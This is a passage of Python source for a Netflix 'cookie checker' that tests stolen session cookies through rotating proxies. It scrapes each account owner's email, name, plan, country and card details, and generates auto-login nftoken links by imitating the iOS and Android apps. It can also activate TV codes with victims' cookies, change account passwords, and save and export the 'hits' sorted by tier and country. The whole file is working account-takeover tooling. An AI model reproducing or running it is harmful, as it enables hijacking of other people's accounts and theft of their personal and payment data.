        sess.mount("http://", HTTPAdapter(pool_connections=8, pool_maxsize=8, max_retries=0))
    sess.trust_env = False
    sess.headers.update(BROWSER_HEADERS)
    return sess


def _set_cookie_safe(session, k, v, domain=".netflix.com", path="/"):
    try:
        session.cookies.set(k, v, domain=domain, path=path)
    except Exception:
        try:
            session.cookies.set(k, v)
        except Exception:
            pass


# ===== NFT token extraction =====

def _find_token_in_json(obj):
    if isinstance(obj, dict):
        for key in ("token", "nftoken", "autoLoginToken", "netflixToken"):
            val = obj.get(key)
            if isinstance(val, str) and len(val) >= 15 and val != "N/A":
                return val
        if "default" in obj and isinstance(obj["default"], dict):
            t = obj["default"].get("token")
            if isinstance(t, str) and len(t) >= 15:
                return t
        for v in obj.values():
            t = _find_token_in_json(v)
            if t:
                return t
    elif isinstance(obj, list):
        for item in obj:
            t = _find_token_in_json(item)
            if t:
                return t
    return None


def _extract_nftoken_from_html(html_text: str) -> str:
    decoded = _decode_js_hex(html_text or "")
    patterns = [
        r'"nftoken"\s*:\s*"([^"]{10,})"',
        r'"autoLoginToken"\s*:\s*"([^"]{10,})"',
        r'"accountAutoLoginToken"\s*:\s*"([^"]{10,})"',
        r'nftoken["\']?\s*[:=]\s*["\']([^"\']{10,})["\']',
        r'[?&]nftoken=([A-Za-z0-9_\-\.%]{10,})',
    ]
    for pat in patterns:
        m = re.search(pat, decoded)
        if m:
            tok = m.group(1).strip()
            if tok and tok != "N/A" and len(tok) >= 10:
                return tok
    ctx = _extract_reactcontext(html_text)
    tok = _deep_find(ctx, ["nftoken", "autoLoginToken", "netflixToken", "accountAutoLoginToken"])
    if tok and len(str(tok)) >= 10:
        return str(tok)
    return ""


def generate_nftoken_ios(cookies: dict, proxy: Optional[str] = None) -> dict:
    if not cookies.get("NetflixId"):
        return {"success": False, "error": "NetflixId missing"}
    proxies = parse_proxy(proxy) if proxy else None
    proxy_options = [proxies, None] if proxies else [None]

    params = {
        "appVersion": "15.48.1",
        "device_type": "NFAPPL-02-",
        "esn": "NFAPPL-02-IPHONE8%3D1-PXA-A2111-D4F5B3A6E7C8D9E0F1A2B3C4D5E6F7A8B9C0D1E2F3A4B5C6",
        "idiom": "phone",
        "iosVersion": "15.8.5",
        "pathFormat": "graph",
        "responseFormat": "json",
        "path": '["account","token","default"]',
        "config": json.dumps({
            "device_type": "NFAPPL-02-", "idiom": "phone",
            "iosVersion": "15.8.5", "appVersion": "15.48.1",
        }),
    }
    headers = {
        "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
        "Accept": "application/json",
        "x-netflix.client.type": "argo",
        "x-netflix.request.routing": json.dumps({
            "path": "/nq/mobile/nqios/~15.48.0/user",
            "control_tag": "iosui_argo",
        }),
        "x-netflix.context": "{}",
        "x-netflix.profiles": "{}",
        "x-netflix.app-version": "15.48.1",
        "x-netflix.idiom": "phone",
        "x-netflix.os.version": "15.8.5",
        "x-netflix.device.model": "iPhone8,1",
    }

    for px in proxy_options:
        try:
            s = requests.Session()
            s.trust_env = False
            for k, v in cookies.items():
                _set_cookie_safe(s, k, v)
            r = s.get(
                NFT_URL_IOS,
                params=params,
                headers=headers,
                timeout=15,
                verify=False,
                proxies=px,
            )
            with contextlib.suppress(Exception):
                s.close()
            if r.status_code == 200:
                token = _find_token_in_json(r.json())
                if token:
                    return {
                        "success": True,
                        "token": token,
                        "pc_url": f"https://www.netflix.com/account?nftoken={token}",
                        "mobile_url": f"https://www.netflix.com/unsupported?nftoken={token}",
                    }
        except Exception:
            continue
    return {"success": False, "error": "iOS endpoint failed"}


def generate_nftoken_android(cookies: dict, proxy: Optional[str] = None) -> dict:
    if not cookies.get("NetflixId"):
        return {"success": False, "error": "NetflixId missing"}
    proxies = parse_proxy(proxy) if proxy else None
    proxy_options = [proxies, None] if proxies else [None]

    payload = {
        "operationName": "CreateAutoLoginToken",
        "variables": {"scope": "WEBVIEW_MOBILE_STREAMING"},
        "extensions": {
            "persistedQuery": {
                "version": 102,
                "id": "76e97129-f4b5-41a0-a73c-12e674896849",
            }
        },
    }
    headers = {
        "User-Agent": "com.netflix.mediaclient/63884 (Linux; U; Android 13)",
        "Accept": "application/json",
        "Content-Type": "application/json",
    }

    for px in proxy_options:
        try:
            s = requests.Session()
            s.trust_env = False
            for k, v in cookies.items():
                _set_cookie_safe(s, k, v)
            r = s.post(
                NFT_URL_ANDROID,
                json=payload,
                headers=headers,
                timeout=12,
                verify=False,
                proxies=px,
            )
            with contextlib.suppress(Exception):
                s.close()
            if r.status_code == 200:
                data = r.json()
                token = (
                    data.get("data", {}).get("createAutoLoginToken")
                    or _find_token_in_json(data)
                )
                if token:
                    return {
                        "success": True,
                        "token": token,
                        "pc_url": f"https://www.netflix.com/account?nftoken={token}",
                        "mobile_url": f"https://www.netflix.com/unsupported?nftoken={token}",
                    }
        except Exception:
            continue
    return {"success": False, "error": "Android endpoint failed"}


def generate_nftoken(cookies: dict, proxy: Optional[str] = None) -> dict:
    res = generate_nftoken_ios(cookies, proxy)
    if res.get("success"):
        return res
    res = generate_nftoken_android(cookies, proxy)
    if res.get("success"):
        return res
    return {
        "success": False,
        "error": "Token endpoints failed",
        "pc_url": "https://www.netflix.com/login",
        "mobile_url": "https://www.netflix.com/unsupported",
    }


# ===== Check logic =====

def _extract_all_details(html_text: str, combo_meta: dict, resp_headers: dict):
    react_ctx = _extract_reactcontext(html_text)
    userinfo = _extract_userinfo(html_text, react_ctx)
    plan_info = _extract_member_plan(html_text, react_ctx)
    growth_info = _extract_growth_account(html_text, react_ctx)
    growth_hold = _extract_growth_hold(html_text)
    pay_info = _extract_payment_info(html_text, react_ctx)
    pnames, pcount = _extract_profiles_list(html_text, react_ctx)
    decoded = _decode_js_hex(html_text)

    email = (
        userinfo.get("emailAddress")
        or userinfo.get("email")
        or userinfo.get("loginId")
        or combo_meta.get("email")
        or _deep_find(react_ctx, ["emailAddress", "email"])
    )
    if not email:
        m = re.search(r'"emailAddress"\s*:\s*"([^"@]+@[^"]+)"', decoded)
        if m:
            email = m.group(1)
    if not email:
        m = re.search(r'([A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,})', decoded)
        if m:
            email = m.group(1)
    email = str(email) if email else "Hidden"

    cc = (
        userinfo.get("countryOfSignup")
        or userinfo.get("currentCountry")
        or userinfo.get("country")
        or combo_meta.get("country")
        or _deep_find(react_ctx, ["countryOfSignup", "currentCountry", "countryCode", "country"])
    )
    if not cc:
        m = re.search(r'"country(?:OfSignup|Code)?"\s*:\s*"([A-Za-z]{2})"', decoded)
        if m:
            cc = m.group(1)
    if not cc:
        for hk, hv in (resp_headers or {}).items():
            if hk.lower() in ("x-netflix-country", "x-country-code") and hv:
                cc = hv.strip()
                break
    cc = str(cc).upper() if cc else "XX"
    if len(cc) > 2:
        cc = cc[:2]
    country_full = COUNTRY_NAMES.get(cc, cc)

    raw_plan_name = plan_info.get("plan_name") or growth_info.get("plan_name") or ""
    quality = plan_info.get("quality") or "N/A"
    max_streams = plan_info.get("max_streams") or "N/A"

    if growth_info.get("canonical_plan"):
        canon = growth_info["canonical_plan"]
        raw_plan_name = canon["name"]
        quality = quality if quality != "N/A" else canon["quality"]
        max_streams = max_streams if max_streams != "N/A" else str(canon["streams"])

    if quality == "N/A":
        q = _deep_find(react_ctx, ["videoQuality"])
        if q:
            quality = QUALITY_MAP.get(str(q).upper(), str(q))
    if max_streams == "N/A":
        ms = _deep_find(react_ctx, ["maxStreams"])
        if ms is not None:
            max_streams = str(ms)

    extra_members = plan_info.get("num_extra_members", 0) or 0
    if not extra_members:
        ne = _deep_find(react_ctx, ["numExtraMembers"])
        if ne is not None and str(ne).isdigit():
            extra_members = int(ne)

    plan_name = _normalize_plan_name(raw_plan_name, quality, max_streams, extra_members)
    if plan_name == "Unknown":
        for k, v in PLAN_MAP.items():
            if k in (raw_plan_name or "").lower():
                plan_name = v["name"]
                break

    if quality == "N/A" and plan_name != "Unknown":
        for info in PLAN_MAP.values():
            if info["name"] == plan_name:
                quality = info["quality"]
                if max_streams == "N/A":
                    max_streams = str(info["streams"])
                break
    if max_streams == "N/A" and plan_name != "Unknown":
        for info in PLAN_MAP.values():
            if info["name"] == plan_name:
                max_streams = str(info["streams"])
                break

    ms_status = (
        userinfo.get("membershipStatus")
        or _deep_find(react_ctx, ["membershipStatus"])
        or ""
    )
    ms_status = str(ms_status).upper()

    final_status = "HIT"
    if ms_status in ("FORMER_MEMBER", "NEVER_MEMBER", "VOLUNTARILY_CANCELLED", "CANCELLED"):
        final_status = "FREE"
    elif ms_status in ("ON_HOLD", "PAYMENT_HOLD", "PAYMENT_DUE", "SUSPENDED"):
        final_status = "ON_HOLD"

    is_on_hold = plan_info.get("is_on_hold") or growth_hold.get("is_on_hold")
    if is_on_hold and final_status == "HIT":
        final_status = "ON_HOLD"

    is_4k = "4K" in quality or "UHD" in quality or plan_name == "Premium"
    if plan_name == "Premium" or is_4k:
        tier = "ULTRA_PREMIUM" if extra_members > 0 else "PREMIUM"
    elif plan_name in ("Standard", "Standard with Ads") or "1080" in quality:
        tier = "STANDARD"
    else:
        tier = "BASIC"

    since = (
        userinfo.get("memberSince")
        or growth_info.get("member_since")
        or _deep_find(react_ctx, ["memberSince"])
        or "Unknown"
    )
    since = _parse_date(since) if since and since != "Unknown" else "Unknown"

    nextbill = (
        plan_info.get("next_billing")
        or growth_info.get("next_billing")
        or "Unknown"
    )
    price = (
        plan_info.get("price")
        or _deep_find(react_ctx, ["planPrice", "formattedPlanPrice", "price"])
        or "Unknown"
    )
    if price and price != "Unknown":
        price = _clean_price(str(price))

    card_display = pay_info.get("payment") or "N/A"
    owner_name = "N/A"
    if userinfo.get("firstName"):
        owner_name = " ".join(
            x for x in (userinfo.get("firstName"), userinfo.get("lastName")) if x
        )

    verified = str(
        userinfo.get(
            "emailVerified",
            userinfo.get("isEmailVerified", userinfo.get("verified", "false")),
        )
    ).lower()
    if verified not in ("true", "false"):
        verified = "true" if verified in ("1", "yes") else "false"

    return {
        "email": email,
        "owner_name": owner_name,
        "plan_name": plan_name,
        "quality": quality,
        "max_streams": max_streams,
        "extra_members": extra_members,
        "cc": cc,
        "country_full": country_full,
        "final_status": final_status,
        "ms_status": ms_status or "CURRENT_MEMBER",
        "tier": tier,
        "since": since,
        "nextbill": nextbill,
        "price": price,
        "card_display": card_display,
        "pnames": pnames,
        "pcount": pcount,
        "verified": verified,
    }


def check_cookie_logic(cookie_text: str, proxy: Optional[str] = None) -> CheckResult:
    cookie_text = cookie_text.strip()
    combo = parse_combo_line(cookie_text)
    if combo:
        cookies = combo.pop("cookies")
        file_meta = combo
    else:
        file_meta = {}
        cookies = auto_parse_cookies(cookie_text)

    clean_cookie_str = format_clean_cookie(cookie_text)

    if not cookies:
        return CheckResult(
            status="INVALID", msg="No cookies found", cookie=clean_cookie_str
        )
    if not any(k in cookies for k in _SESSION_KEYS):
        return CheckResult(
            status="INVALID", msg="No session cookies", cookie=clean_cookie_str
        )

    proxies = parse_proxy(proxy) if proxy else None
    session = _new_session()
    for k, v in cookies.items():
        _set_cookie_safe(session, k, v)

    urls = [NETFLIX_URL, NETFLIX_ACCOUNT_URL, NETFLIX_YOUR_ACCOUNT_URL]
    last_err = "No response"
    html_text = ""
    final_url = ""
    resp_headers = {}

    try:
        for url in urls:
            try:
                r = session.get(
                    url,
                    timeout=(CONNECT_TIMEOUT, READ_TIMEOUT),
                    proxies=proxies,
                    verify=False,
                    allow_redirects=True,
                )
            except Exception as e:
                last_err = f"Network: {type(e).__name__}"
                continue

            if r.status_code in (403, 407, 429):
                return CheckResult(
                    status="BLOCKED",
                    msg=f"HTTP {r.status_code}",
                    cookie=clean_cookie_str,
                    proxy_used=proxy or "",
                )
            if r.status_code != 200:
                last_err = f"HTTP {r.status_code}"
                continue

            html_text = r.text or ""
            final_url = str(r.url or "")
            resp_headers = dict(r.headers or {})

            if "/login" in final_url.lower():
                return CheckResult(
                    status="EXPIRED",
                    msg="Dead Cookie",
                    cookie=clean_cookie_str,
                    proxy_used=proxy or "",
                )

            if html_text and (
                "userInfo" in html_text
                or "reactContext" in html_text
                or "MemberPlan" in html_text
                or "Growth" in html_text
            ):
                break
    finally:
        with contextlib.suppress(Exception):
            session.close()

    if not html_text:
        return CheckResult(
            status="ERROR", msg=last_err, cookie=clean_cookie_str,
            proxy_used=proxy or "",
        )

    if "/login" in final_url.lower():
        return CheckResult(
            status="EXPIRED", msg="Dead Cookie", cookie=clean_cookie_str,
            proxy_used=proxy or "",
        )

    if not (
        "userInfo" in html_text
        or "reactContext" in html_text
        or "MemberPlan" in html_text
        or "Growth" in html_text
    ):
        return CheckResult(
            status="BLOCKED",
            msg="Unexpected page (proxy/captcha?)",
            cookie=clean_cookie_str,
            proxy_used=proxy or "",
        )

    details = _extract_all_details(html_text, file_meta, resp_headers)

    nft_res = generate_nftoken(cookies, proxy)
    token = nft_res.get("token", "N/A")
    if not nft_res.get("success") or token in ("N/A", "", None):
        tok_val = _extract_nftoken_from_html(html_text)
        if tok_val:
            token = tok_val
            pc_url = f"https://www.netflix.com/account?nftoken={token}"
            phone_url = f"https://www.netflix.com/unsupported?nftoken={token}"
        else:
            token = "N/A"
            pc_url = nft_res.get("pc_url") or "https://www.netflix.com/login"
            phone_url = nft_res.get("mobile_url") or "https://www.netflix.com/unsupported"
    else:
        pc_url = nft_res.get("pc_url") or f"https://www.netflix.com/account?nftoken={token}"
        phone_url = nft_res.get("mobile_url") or f"https://www.netflix.com/unsupported?nftoken={token}"

    return CheckResult(
        status=details["final_status"],
        msg=details["final_status"],
        email=details["email"],
        owner_name=details["owner_name"],
        plan=details["plan_name"],
        tier=details["tier"],
        country_code=details["cc"],
        country_name=details["country_full"],
        next_billing=details["nextbill"],
        price=details["price"],
        card_display=details["card_display"],
        profiles=details["pcount"],
        profile_names=", ".join(details["pnames"]) if details["pnames"] else "N/A",
        profile_name=details["pnames"][0] if details["pnames"] else "N/A",
        member_since=details["since"],
        video_quality=details["quality"],
        screens=details["max_streams"],
        member_status=details["ms_status"],
        login_url=pc_url,
        pc_url=pc_url,
        phone_url=phone_url,
        nftoken=token,
        cookie=clean_cookie_str,
        proxy_used=proxy or "",
        attempts=1,
        extra_members=details["extra_members"],
        verified=details["verified"],
        issues=[],
    )


def check_with_retry(cookie_text: str, proxy_pool: ProxyPool,
                     retry_count: int, stop_flag: threading.Event) -> CheckResult:
    max_attempts = max(1, retry_count)
    if proxy_pool and proxy_pool.has:
        max_attempts = max(max_attempts, 4)

    last = CheckResult(
        status="ERROR",
        msg="No attempts made",
        cookie=format_clean_cookie(cookie_text),
    )

    for attempt in range(1, max_attempts + 1):
        if stop_flag and stop_flag.is_set():
            last.msg = "Stopped"
            break

        proxy = proxy_pool.get() if (proxy_pool and proxy_pool.has) else None
        try:
            result = check_cookie_logic(cookie_text, proxy=proxy)
        except Exception as e:
            result = CheckResult(
                status="ERROR",
                msg=f"{type(e).__name__}: {e}",
                cookie=format_clean_cookie(cookie_text),
            )

        result.attempts = attempt
        last = result

        if result.status in ("HIT", "ON_HOLD", "FREE"):
            return result

        if result.status == "BLOCKED":
            if proxy:
                proxy_pool.mark_failed(proxy)
            continue

        if result.status == "ERROR":
            if proxy:
                proxy_pool.mark_failed(proxy)
            continue

        if result.status in ("EXPIRED", "INVALID"):
            if proxy and proxy_pool and proxy_pool.has and attempt == 1:
                proxy_pool.mark_failed(proxy)
                continue
            return result

    if not last.msg:
        last.msg = f"Failed after {max_attempts} attempts"
    return last


# ===== TV & Password =====

def tv_activate(cookies_list, code, proxy_pool=None, stop_flag=None, progress_cb=None):
    code = re.sub(r"\D", "", (code or "").strip())[:12]
    if not code:
        return False, "TV code must contain numbers.", None

    last_error = "Unknown failure"
    for i, (email, cookie) in enumerate(cookies_list):
        if stop_flag and stop_flag.is_set():
            return False, "Stopped by user.", None
        if progress_cb:
            try:
                progress_cb(i, len(cookies_list), email)
            except Exception:
                pass

        cookies = auto_parse_cookies(cookie)
        if not cookies:
            continue

        proxy = proxy_pool.get() if (proxy_pool and proxy_pool.has) else None
        proxies = parse_proxy(proxy) if proxy else None

        try:
            s = requests.Session()
            s.trust_env = False
            s.headers.update(BROWSER_HEADERS)
            if proxies:
                s.proxies = proxies
            for k, v in cookies.items():
                _set_cookie_safe(s, k, v)

            csrf = ""
            try:
                r = s.get(
                    "https://www.netflix.com/account/tv/activate",
                    timeout=15,
                    verify=False,
                )
                if r.status_code == 200:
                    for pat in (
                        r'<meta\s+name="csrf-token"\s+content="([^"]+)"',
                        r'"csrfToken"\s*:\s*"([^"]+)"',
                        r'"csrf"\s*:\s*\{\s*"value"\s*:\s*"([^"]+)"',
                        r'name="csrf"\s+value="([^"]+)"',
                    ):
                        m = re.search(pat, r.text, re.IGNORECASE)
                        if m:
                            csrf = m.group(1)
                            break
            except Exception:
                pass

            common_headers = {
                "X-Requested-With": "XMLHttpRequest",
                "Referer": "https://www.netflix.com/account/tv/activate",
                "Origin": "https://www.netflix.com",
                "Accept": "application/json, text/javascript, */*; q=0.01",
            }

            attempts = [
                (
                    "https://www.netflix.com/account/tv/activate",
                    {"code": code, "tvCode": code, "csrf": csrf},
                    "form",
                ),
                (
                    "https://www.netflix.com/tv8",
                    {"code": code, "csrf": csrf},
                    "form",
                ),
                (
                    "https://www.netflix.com/account/tv/activate",
                    {"code": code, "tvCode": code},
                    "json",
                ),
            ]

            cookie_blocked = False
            for url, payload, mode in attempts:
                try:
                    if mode == "json":
                        r = s.post(
                            url,
                            json=payload,
                            headers=common_headers,
                            timeout=15,
                            verify=False,
                        )
                    else:
                        r = s.post(
                            url,
                            data=payload,
                            headers=common_headers,
                            timeout=15,
                            verify=False,
                        )
                    txt = r.text.lower()

                    if any(p in txt for p in (
                        '"success":true',
                        '"isactivated":true',
                        '"activated":true',
                        "successfully activated",
                        "tv code has been",
                        "code has been activated",
                        "you can now stream",
                    )):
                        if (
                            "invalid" not in txt
                            and "expired" not in txt
                            and '"error"' not in txt[:300]
                        ):
                            return True, f"TV Code {code} activated with {email}!", email

                    if any(k in txt for k in ("invalid", "expired", "not found", "incorrect")):
                        last_error = "Invalid or expired TV code"
                        break

                    if any(k in txt for k in (
                        "sign in", "login required", "unauthorized", "must be logged in"
                    )):
                        last_error = "Cookie lacks TV activation permission"
                        cookie_blocked = True
                        break

                    if r.status_code == 200:
                        snippet = re.sub(r"\s+", " ", r.text[:200]).strip()
                        last_error = f"No success marker. Response: {snippet}"
                except Exception as e:
                    last_error = f"{type(e).__name__}: {e}"
                    continue

            if cookie_blocked:
                continue
        except Exception as e:
            last_error = f"{type(e).__name__}: {e}"
            if proxy and proxy_pool:
                proxy_pool.mark_failed(proxy)
            continue

    return False, f"TV activation failed → {last_error}", None


def change_password(netflix_id, old_pw, new_pw, proxy=None):
    proxies = parse_proxy(proxy) if proxy else None
    try:
        s = requests.Session()
        s.trust_env = False
        s.headers.update(BROWSER_HEADERS)
        if proxies:
            s.proxies = proxies
        _set_cookie_safe(s, "NetflixId", netflix_id)

        s.get(
            "https://www.netflix.com/account/security",
            timeout=15,
            verify=False,
        )
        payload = {"currentPassword": old_pw, "newPassword": new_pw}
        res = s.post(
            "https://www.netflix.com/account/changePassword",
            json=payload,
            timeout=15,
            verify=False,
        )
        if res.status_code == 200:
            data = res.json()
            if data.get("success") or "success" in res.text.lower():
                return True, "Password changed successfully!"
            return False, data.get("error", "Unknown error (check old password)")
        return False, f"HTTP {res.status_code}: Old password might be wrong or API changed."
    except Exception as e:
        return False, f"Error: {e}"


# ===== DB =====

_HITS_SCHEMA = [
    ("email", "TEXT PRIMARY KEY"),
    ("status", "TEXT"),
    ("tier", "TEXT"),
    ("country", "TEXT"),
    ("country_name", "TEXT"),
    ("plan", "TEXT"),
    ("price", "TEXT"),
    ("next_billing", "TEXT"),
    ("card_display", "TEXT"),
    ("profiles", "INTEGER"),
    ("profile_names", "TEXT"),
    ("profile_name", "TEXT"),
    ("member_since", "TEXT"),
    ("video_quality", "TEXT"),
    ("screens", "TEXT"),
    ("member_status", "TEXT"),
    ("login_url", "TEXT"),
    ("pc_url", "TEXT"),
    ("phone_url", "TEXT"),
    ("nftoken", "TEXT"),
    ("cookie", "TEXT"),
    ("extra_members", "INTEGER"),
    ("verified", "TEXT"),
    ("timestamp", "TEXT"),
]

_HITS_COLS = [name for name, _ in _HITS_SCHEMA]


def init_db(db_path="netflix_hits.db"):
    with _DB_LOCK:
        conn = sqlite3.connect(db_path)
        try:
            cols = ", ".join(f"{n} {t}" for n, t in _HITS_SCHEMA)
            conn.execute(f"CREATE TABLE IF NOT EXISTS hits ({cols})")
            existing = {r[1] for r in conn.execute("PRAGMA table_info(hits)")}
            for name, typ in _HITS_SCHEMA:
                if name not in existing:
                    try:
                        base_type = typ.split("PRIMARY KEY")[0].strip()
                        conn.execute(f"ALTER TABLE hits ADD COLUMN {name} {base_type}")
                    except Exception:
                        pass
            conn.commit()
        finally:
            conn.close()


def save_hit_db(r: CheckResult, db_path="netflix_hits.db"):
    if r.status not in ("HIT", "ON_HOLD", "FREE"):
        return
    with _DB_LOCK:
        try:
            conn = sqlite3.connect(db_path, timeout=15)
            placeholders = ",".join("?" * len(_HITS_COLS))
            conn.execute(
                f"INSERT OR REPLACE INTO hits ({','.join(_HITS_COLS)}) VALUES ({placeholders})",
                (
                    r.email, r.status, r.tier, r.country_code, r.country_name, r.plan,
                    r.price, r.next_billing, r.card_display, r.profiles, r.profile_names,
                    r.profile_name, r.member_since, r.video_quality, r.screens,
                    r.member_status, r.login_url, r.pc_url, r.phone_url, r.nftoken,
                    r.cookie, r.extra_members, r.verified,
                    datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                ),
            )
            conn.commit()
            conn.close()
        except Exception:
            pass


# ===== Export helpers =====

def _nftoken_of(r) -> str:
    tok = getattr(r, "nftoken", None)
    if tok and str(tok).strip() not in ("N/A", "", "None"):
        return str(tok).strip()
    for u in (
        getattr(r, "pc_url", ""),
        getattr(r, "phone_url", ""),
        getattr(r, "login_url", ""),
    ):
        if u and "nftoken=" in u:
            val = u.split("nftoken=", 1)[1].split("&", 1)[0]
            if val:
                return val
    return ""


def _encode_token(token: str) -> str:
    token = (token or "").strip()
    if not token:
        return ""
    if "%" in token:
        return token
    return quote(token, safe="")


def _build_nft_url(base: str, r) -> str:
    tok = _nftoken_of(r)
    if not tok:
        return ""
    return f"{base}?nftoken={_encode_token(tok)}"


def _pc_url(r) -> str:
    url = _build_nft_url("https://netflix.com/login", r)
    if url:
        return url
    if getattr(r, "login_url", "") and r.login_url != "N/A" and "login" not in r.login_url:
        return r.login_url
    return "https://www.netflix.com/login"


def _mob_url(r) -> str:
    url = _build_nft_url("https://netflix.com/login", r)
    if url:
        return url
    return "https://www.netflix.com/unsupported"


def _tv_url(r) -> str:
    url = _build_nft_url("https://www.netflix.com/tv2", r)
    if url:
        return url
    return "https://www.netflix.com/tv"


def _phone_url(r) -> str:
    return _mob_url(r)


def _cookie_line(r) -> str:
    c = getattr(r, "cookie", "") or ""
    if c:
        return c
    tok = _nftoken_of(r)
    return f"NetflixId={tok}" if tok else ""


def _account_block(r) -> str:
    flag = country_flag(r.country_code)
    cname = r.country_name or COUNTRY_NAMES.get((r.country_code or "XX").upper(), r.country_code or "XX")
    return (
        f"{flag} Email: {r.email}\n"
        f"Status: {r.status}\n"
        f"Plan: {r.plan}\n"
        f"Tier: {r.tier}\n"
        f"Country: {flag} {r.country_code} - {cname}\n"
        f"Price: {r.price}\n"
        f"Next billing: {r.next_billing}\n"
        f"Quality: {r.video_quality} x {r.screens}\n"
        f"Profiles: {r.profiles} ({r.profile_names})\n"
        f"Member since: {r.member_since}\n"
        f"Card: {r.card_display}\n"
        f"Extra members: {r.extra_members}\n"
        f"Verified: {r.verified}\n"
        f"PC Login: {_pc_url(r)}\n"
        f"TV Login: {_tv_url(r)}\n"
        f"MOB Login: {_mob_url(r)}\n"
        f"Cookie: {_cookie_line(r)}"
    )


def build_results_zip(hits) -> io.BytesIO:
    zb = io.BytesIO()

    by_tier_country = defaultdict(lambda: defaultdict(list))
    for r in hits:
        tier = (r.tier or "OTHER").upper()
        if tier not in _TIER_FOLDER:
            tier = "OTHER"
        cc = (r.country_code or "XX").upper()
        by_tier_country[tier][cc].append(r)

    with zipfile.ZipFile(zb, "w", zipfile.ZIP_DEFLATED) as z:
        detailed = []
        links = []
        clean = []
        for r in hits:
            label = country_label(r.country_code, r.country_name)
            flag = country_flag(r.country_code)
            detailed.append(_account_block(r))
            links.append(
                f"{flag} {r.email} | {label} | Tier: {r.tier}\n"
                f"PC  : {_pc_url(r)}\n"
                f"TV  : {_tv_url(r)}\n"
                f"MOB : {_mob_url(r)}"
            )
            clean.append(
                f"{flag} {r.email} | {r.status} | {r.plan} | "
                f"{r.tier} | {r.country_code} | {_cookie_line(r)}"
            )

        z.writestr("All_Hits_Detailed.txt",
                   "\n\n".join(detailed).encode("utf-8", "replace"))
        z.writestr("Login_Links.txt",
                   "\n\n".join(links).encode("utf-8", "replace"))
        z.writestr("Cookies_Clean.txt",
                   "\n".join(clean).encode("utf-8", "replace"))

        for tier, countries in sorted(by_tier_country.items()):
            tier_folder = _TIER_FOLDER.get(tier, "OTHER")
            for cc, group in sorted(countries.items()):
                flag = country_flag(cc)
                cname = COUNTRY_NAMES.get(cc, cc)
                header = (
                    f"{tier_folder}\n"
                    f"{flag} {cc} - {cname}\n"
                    f"Total accounts: {len(group)}\n"
                    + "=" * 48
                    + "\n\n"
                )
                body = "\n\n".join(_account_block(r) for r in group)
                fname = f"{flag} {cc} - {cname}.txt"
                z.writestr(f"{tier_folder}/{fname}",
                           (header + body).encode("utf-8", "replace"))

    zb.seek(0)
    return zb


def build_results_txt(hits) -> bytes:
    lines = [
        "🌍 Netflix Checker Results",
        f"Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
        f"Total accounts: {len(hits)}",
        "=" * 50,
        "",
    ]
    for r in hits:
        lines.append(_account_block(r))
        lines.append("----------------------------------------")
    return "\n".join(lines).encode("utf-8", "replace")
